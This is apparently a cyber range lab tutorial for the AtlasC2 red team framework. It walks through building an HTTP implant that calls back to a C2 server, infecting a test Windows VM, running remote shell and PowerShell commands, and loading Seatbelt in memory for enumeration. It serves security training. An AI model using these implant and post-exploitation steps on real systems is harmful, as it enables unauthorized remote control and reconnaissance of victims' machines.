## **INTRODUCTION**

- Atlas is a C2 Framework written in C# that is centered around **Stage 1 operations** during red team engagements.
    
- Atlas is based around gaining a foothold within an environment and further utilizing it to smuggle in C# post-exploitation tools utilizing an HTTP-based implant.
    
- Atlas currently targets only **Windows environments**
    

## **ATLAS C2 TOPICS**

1. Setup.
    
2. Listener Management.
    
3. Implant Management.
    
4. Post-exploitation with Atlas C2.
    

## **LAB ACCESS GUIDELINES**

- To support the completion of this scenario, you are provided access to a Windows system (**Titan**) that will be used as your Atlas C2 (command and control) server.
    
- You will also be provided with access to another Windows system (**Windows**) that will serve as your test system for Atlas C2's implant.
    
- Browser-based access to both systems is provided via the GUI web service.
    

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|**Titan**|192.168.125.15|operator|Pass123!|
|**Windows**|192.168.125.20|sky|Pass123!|

For VPN access steps see the **Rules** section.

## **1. SETUP**

Atlas can be installed by cloning its codebase from its official GitHub page. Atlas C2's GitHub page can be found below:

- https://github.com/Gr1mmie/AtlasC2
    

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/be56ca8e_atlasc2-github.png)

AtlasC2 has already been installed on the Windows C2 system you have been provided access to (`Titan`).

Login to the system using the web service for browser-based access.

Once logged, open a file explorer window and navigate to the folder below and double-click on the Atlas C2 project file (`AtlasC2b.sln`) to open it.

```
C:\Users\operator\Tools\AtlasC2
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/27cbe745_atlas-install-folder.png)

This will open the Atlas C2 program in Visual Studio.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/95daceaa_atlas-visual-studio.png)

## **Building Atlas**

By default, implants will connect to **port 8080** on the **localhost** address of your C2 server. If you would like to change this, you can do so from this class file in the project:

`AtlasC2b/Implant/Program.cs`

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/eeb67158_atlas-default-port.png)

In order for the implant to connect to your C2 server from a remote host, you will need to change the localhost value to the IP address of your C2 server. You will leave the connect port at its default value (**8080**).

Change the "**localhost**" string in the line of code above to "**192.168.125.15**" and save the file using the save shortcut; `Ctrl+S`.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/f950624f_change-localhost-address.png)

To build the solution, open the **Build** menu and click on the **Build Solution** option. You can also use the `Ctrl+Shift+B` shortcut to do the same thing

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/6a64c9b9_build-atlas-c2.png)

Confirm that the solution was built successfully from the output window.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/2158eaa0_atlas-build-all.png)

## **Starting Atlas C2**

To start Atlas C2, you will need to open 2 **PowerShell** terminal Windows.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/c443262a_powershell-terminals.png)

**TeamServer**

In the first PowerShell terminal, navigate to the folder below and execute `TeamServer.exe` to launch Atlas C2's team server.

```
cd C:\Users\operator\Tools\AtlasC2\TeamServer\bin\Release\net5.0
.\TeamServer.exe
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/179636d4_start-teamserver.png)

**Client**

In the second PowerShell terminal, navigate to the folder below and execute `Client.exe` to launch Atlas C2's client program.

```
cd C:\Users\operator\Tools\AtlasC2\Client\bin\Release\net5.0
.\Client.exe
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/6cd35fe9_start-client.png)

Make sure both terminal windows remain open throughout your time in this scenario.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/ba0e2cd1_both-powershell-terminals.png)

## **2. LISTENER MANAGEMENT**

### **Starting a Listener**

To create a new listener, you can use the `StartListener` command. The format for this command's usage is as follows:

`startlistener [listener-name] [listener-port]`

To start a new listener, execute the command below in the PowerShell window running Atlas C2's client program.

```
startlistener http 8080
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/83f18b5a_start-listener.png)

### **Viewing Listeners**

To view all listeners on your TeamServer, you can use the `listeners` command.

To list the details of a specific listener, use the `viewlistener` command. The format for this command's usage is as follows:

`viewlistener [listener-name]`

Run the commands below in your AtlasC2 client to see the details of the listener you just started.

```
listeners
viewlistener http
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/b0baf042_view-listener.png)

### **Delete Listeners**

To delete a listener on your server, you can use the `removelistener` command. The format for this command's usage is as follows:

`removelistener [listener-name]`

Run the commands below in your AtlasC2 client to delete the listener you just created.

```
removelistener http
listeners
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/96276a2f_remove-listener.png)

## **3. IMPLANT MANAGEMENT**

### **Transferring the implant to your target**

Before you start interacting with an implant, recreate the listener you just deleted with the command below.

```
startlistener http 8080
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/83f18b5a_start-listener.png)

You now need to transfer the AtlasC2 implant to the Windows system provided as a test target. To do this, first, navigate to the folder below in a file explorer Window.

```
C:\Users\operator\Tools\AtlasC2\Implant\bin\Release
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/083b5b2f_implant-folder.png)

Copy the `Implant.exe` file to the `C:\Users\operator\Payloads` folder. You can use the shortcut on the Quick Access panel on the left side of the file explorer window to navigate there.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/944f652f_payloads-folder-1.png)

### **Infecting your Windows Target**

From your CYBER RANGES scenario control panel, open a session on the `Windows` system. On the desktop of this system, open the Payloads folder using the available shortcut.

Inside it, you should find the `Implant.exe` file you generated from your Atlas C2 server.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/bc0631f7_payloads-network-share.png)

Double-click this file to execute the implant. Select the **Run** option in the prompt that comes up.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/0b19d953_run-implant.png)

A blank console window will appear, do not close this window as this will kill your implant's process.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/9fa828be_implant-window.png)

### **Implant interaction**

Go back to your attack windows system (`Titan`) in your CYBER RANGES control panel.

In the PowerShell window running the AtlasC2 client, use the `implants` commands to view the connected implants.

```
implants
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/da9d9d25_list-implants.png)

To interact with an implant, you can use the `connect` command. The format for this command's usage is as follows:

`connect [implant-id]`

Execute the commands below to interface with the connected implant and view details about it.

```
connect [enter-your-implant-id]
viewimplant
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/087bb80b_connect-to-implant.png)

To disconnect from the implant menu and go back to the main client menu, use the `disconnect` command.

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/0c9d5af5_disconnect-implant.png)

### **Task management**

Most actions in AtlasC2 are carried out using Tasks. To view all available tasks, input the `Tasks` command

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/907c969c_tasks.png)

**Configuring a task**

- To select a task, use the `SetTask` command.
    
- To view the task's available parameters, use the `TaskOpts` command.
    
- To configure/set a task parameter use the `SetTaskOpt` command.
    
- To execute a task, use the `SendTask` command.
    

You will use all of these commands to select, configure and execute tasks in the next section.

## **4. POST-EXPLOITATION WITH ATLAS C2**

### **Shell commands**

Atlas C2 provides operators with the ability to execute basic shell commands through the `CMDShell` task. Some frequently used navigation commands are already built-in into the implant such as `pwd`, `cd` and `ls`.

Reconnect to your implant and execute the commands below to perform some simple navigation tasks.

```
pwd
cd C:\Users\
ls .
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/9b56ad61_basic-navigation.png)

Any command that is not built into the Altas implant by default can be executed through the `CMDShell` task.

To execute the `ipconfig` command on your target system through the Atlas implant, run the commands below.

```
SetTask CMDShell
TaskOpts
SetTaskOpt command ipconfig
SendTask
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/91e16a3d_cmdshell-command.png)

###   
  
**PowerShell**

Aside from basic shell commands, Atlas also provides operators with the capability to execute PowerShell commands through the `PSShell` task.

To list the processes running on the target system using the `Get-Process` command-let, execute the commands below.

```
SetTask PSShell
TaskOpts
SetTaskOpt command Get-Process
SendTask
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/af24861f_powershell-command.png)

### **Executing .NET assemblies in memory**

Like a lot of popular C2 frameworks in the modern day, AtlasC2 allows a user to execute .NET assemblies in memory. This feature allows an operator to make use of the multiple post-exploitation tools developed for the .NET framework.

The process to execute .NET assemblies takes a few steps which are covered in the sections below.

You will be using AtlasC2 to execute the popular .NET enumeration tool; `Seatbelt`.

- https://github.com/GhostPack/Seatbelt
    

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/a38cabd7_seatbelt-github.png)

**1) Load assembly in memory**

First, you must use the `ByteConvert` command to convert a locally stored or remote .NET assembly file into a byte array. The ByteConvert command will store this file in the `assemBytes` variable.

Once this is done, the `Load` command is used to load the assembly into the implant process.

> **NOTE:**
> 
> - `ByteConvert` must be told whether the file is local or remote.
>     
> - In this case, Seatbelt is located on your local system. So you will use the `ByteConvert` command with the **false** parameter specified.
>     

The format for the ByteConvert utilities' usage is as follows.

`ByteConvert [isRemote] [filePath] <timeout> <retryCount>`

To load the `Seatbelt.exe` assembly in memory, run the commands below from your implant interaction menu.

```
ByteConvert false C:\Users\operator\Tools\Seatbelt\Seatbelt.exe
SetTask Load
TaskOpts
SendTask
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/8d157a9f_load-net-assembly.png)

**2) View assemblies loaded in memory**

To view the assemblies that you have loaded into the implant's process, use the `AssemQuery` and `AssemMethodQuery` tasks:

- `AssemQuery` - returns all loaded assemblies.
    
- `AssemMethodQuery` - returns all public methods pertaining to a loaded assembly
    

To view the details about the assemblies loaded in your implant's memory, execute the commands below.

```
SetTask AssemQuery
SendTask
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/caa4d809_assembly-query.png)

As you can see, the `Seatbelt` assembly has been successfully loaded into the implant's memory.

To view all public methods available from Seatbelt, execute the commands below:

```
SetTask AssemMethodQuery
TaskOpts
SetTaskOpt assemName Seatbelt
SendTask
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/d4edcdcd_dotnet-public-methods.png)

**3) Executing .NET assemblies in memory**

To execute the .NET assemblies loaded in your implant's memory, you will use the `ExecuteAssem` command.

This command takes 2 parameters:

- `assemName` - The name of the assembly you would like to execute.
    
- `assemParams` - The parameters you would like to pass to your assembly
    

You can use it to execute any one of the numerous Seatbelt commands found here: _https://github.com/GhostPack/Seatbelt#command-groups_

The example below will execute Seatbelt's `OSInfo` command to list basic system information about the target system. Feel free to replace it with any other command you'd like to from Seatbelt's various options.

```
SetTask ExecuteAssem
TaskOpts
SetTaskOpt assemName Seatbelt
SetTaskOpt assemParams OSInfo
SendTask
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/1d1245b2_execute-seatbelt.png)

### **Closing an implant**

To exit an implant permanently, use the `killswitch` command from the implant interaction menu. This will take you back to the main AtlasC2 client menu.

```
killswitch
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/f5166980_killswitch.png)

To remove an implant from the Atlas C2 database, use the `removeimplant` command. The format for this command's usage is as follows:

`removeimplant [implant-id]`

Remove the implant you just exited from using the commands below.

```
implants
removeimplant [enter-your-implant-id]
implants
```

![](https://cdn.cyberranges.com/public/user/63e3554103272a001da0e6fc/41d66294_remove-implant.png)

This concludes the tutorial for Atlas C2's usage. It's important to note that AtlasC2 is still in a very early stage of development.

While it may not have the advanced features found in mature C2 frameworks, it does possess quite a number of capabilities that can be useful in real-world engagements.